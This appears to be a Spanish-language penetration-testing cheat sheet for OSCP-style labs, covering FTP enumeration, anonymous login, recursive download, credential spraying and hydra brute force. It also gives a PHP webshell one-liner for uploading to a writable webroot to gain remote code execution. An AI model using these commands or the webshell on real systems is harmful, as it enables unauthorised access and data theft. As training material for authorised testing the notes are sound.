# FTP (21)

> Protocolo de transferencia de archivos en texto claro. Servidores típicos: **vsftpd**, **ProFTPD**, **Pure-FTPd**, **FileZilla Server** (Windows). Puerto de control 21, datos 20 (activo) o un puerto alto (pasivo).
> Qué buscamos: **login anónimo**, **credenciales débiles**, **archivos sensibles**, **permiso de escritura** (sobre todo si el directorio FTP es el webroot) y **versiones vulnerables**.

## 🧭 Ruta rápida

1. **Banner y versión** (`nmap -sC -sV`) → apunta el software exacto.
2. Prueba **login anónimo** (`anonymous:anonymous`). Si entra → descarga todo y revisa credenciales/backups/claves.
3. Si tienes **escritura** y el FTP sirve el webroot → sube webshell → RCE (ver [../02-Web.md](../02-Web.md)).
4. ¿Versión vulnerable? (p. ej. vsftpd 2.3.4) → searchsploit.
5. ¿Credenciales vistas en otro servicio? → pruébalas aquí.
- **Deja FTP y pasa al siguiente si:** no hay anónimo, ni escritura útil, ni versión vulnerable, y no tienes credenciales que probar.

---

## 1. Banner y versión

```bash
nmap -p21 -sV -sC $IP
nc -nv $IP 21                 # lee el banner (220 ...)
telnet $IP 21
# vía TLS (FTPS)
openssl s_client -connect $IP:21 -starttls ftp
```
Anota el software y versión exactos → búscalos en searchsploit.

## 2. Scripts NSE

```bash
nmap -p21 --script ftp-anon,ftp-syst,ftp-bounce $IP
```
- `ftp-anon`: ¿permite `anonymous`?
- `ftp-syst`: tipo de sistema y `STAT` (config del servidor).
- `ftp-bounce`: ataque FTP bounce (poco común hoy).

## 3. Login anónimo

```bash
ftp $IP
# usuario: anonymous   contraseña: anonymous (o vacía)
```
Comandos dentro del cliente FTP:
```
ls -la            # lista todo, incluidos ocultos
binary            # modo binario (¡antes de descargar binarios/zip!)
ascii             # modo texto
cd <dir>
get <fichero>     # descarga a tu máquina
mget *            # descarga todo
put <fichero>     # sube (prueba si hay escritura)
prompt            # desactiva confirmación en mget/mput
bye
```

### Descarga recursiva completa
```bash
wget -r ftp://anonymous:anonymous@$IP/
# con credenciales:
wget -r ftp://USER:PASS@$IP/
# solo listar estructura sin bajar:
lftp -u anonymous,anonymous $IP -e "find; bye"
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `wget -r` | *recursive* | descarga todo el árbol de carpetas |
| `ftp` → `binary` | — | modo binario (obligatorio para binarios/zip) |
| `ftp` → `get`/`put`/`mget` | — | descargar / subir / descargar varios |
| `hydra -t 4` | *tasks* | nº de conexiones en paralelo (FTP suele limitar) |

## 4. Con credenciales encontradas

```bash
ftp $IP            # introduce user/pass
# netexec valida credenciales FTP en masa:
nxc ftp $IP -u users.txt -p pass.txt
```

## 5. Fuerza bruta (si hay usuario válido)

```bash
hydra -l <user> -P /usr/share/wordlists/rockyou.txt ftp://$IP -t 4
hydra -L users.txt -P pass.txt ftp://$IP -t 4
```
> En OSCP, probar credenciales **ya encontradas** rinde más que rockyou a ciegas.

## 6. Configuraciones peligrosas a detectar

- **Login anónimo con lectura** → descarga todo; busca credenciales, backups, claves.
- **Login anónimo con escritura** → sube ficheros. Si el FTP **sirve el webroot** (`/var/www/html`, IIS `wwwroot`), sube una webshell y ejecútala por HTTP → RCE.
  ```bash
  # prueba de escritura
  ftp $IP            # put prueba.txt  → ¿aparece por HTTP en http://$IP/prueba.txt?
  echo '<?php system($_GET["c"]); ?>' > sh.php   # y put sh.php
  ```
- **vsftpd 2.3.4** → backdoor conocido (puerto 6200). Lee y adapta el exploit.
- **Credenciales reutilizadas** → la misma pareja user/pass suele valer en SSH/SMB.
- **`FTP bounce`** → usar el FTP como proxy para escanear otros hosts (raro).

## 7. Qué llevarte

- [ ] Versión exacta del servidor → searchsploit.
- [ ] ¿Anónimo? ¿lectura/escritura?
- [ ] Ficheros descargados revisados (credenciales, claves, configs) → `loot/`.
- [ ] ¿Escritura en webroot? → webshell → RCE.
- [ ] Credenciales encontradas probadas en otros servicios.
